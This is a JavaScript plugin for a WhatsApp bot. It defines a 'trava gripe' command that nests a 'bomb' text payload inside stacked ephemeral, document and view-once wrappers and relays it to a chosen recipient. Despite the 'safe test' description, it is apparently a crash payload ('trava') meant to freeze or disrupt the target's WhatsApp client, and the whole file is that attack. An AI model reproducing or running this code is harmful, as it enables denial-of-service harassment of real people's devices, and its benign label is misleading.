import { PREFIX } from "../../../config.js";
import { executarTrava, novoId, bombaVariada, numero } from "../../../utils/travaLib.js";

const mod = {
  slug: "gripe",
  nome: "gripe",
  async run(sock, jid, opts = {}) {
    const n = Math.min(numero(opts, "n", 40), 80);
    const voltas = Math.min(numero(opts, "voltas", 1), 2);

    for (let v = 0; v < voltas; v++) {
      let interno = { extendedTextMessage: { text: bombaVariada(n) } };

      for (let i = 0; i < 2; i++) {
        interno = {
          ephemeralMessage: {
            message: { documentWithCaptionMessage: { message: { viewOnceMessageV2: { message: interno } } } },
          },
        };
      }

      await sock.relayMessage(jid, interno, { messageId: novoId() });
    }
  },
};

export default {
  name: "gripe",
  description: "Teste seguro de texto dentro de wrappers encadeados.",
  commands: ["gripe", "trava-gripe"],
  usage: `${PREFIX}trava gripe --n 40 --voltas 1`,
  handle: (ctx) => executarTrava(ctx, mod),
};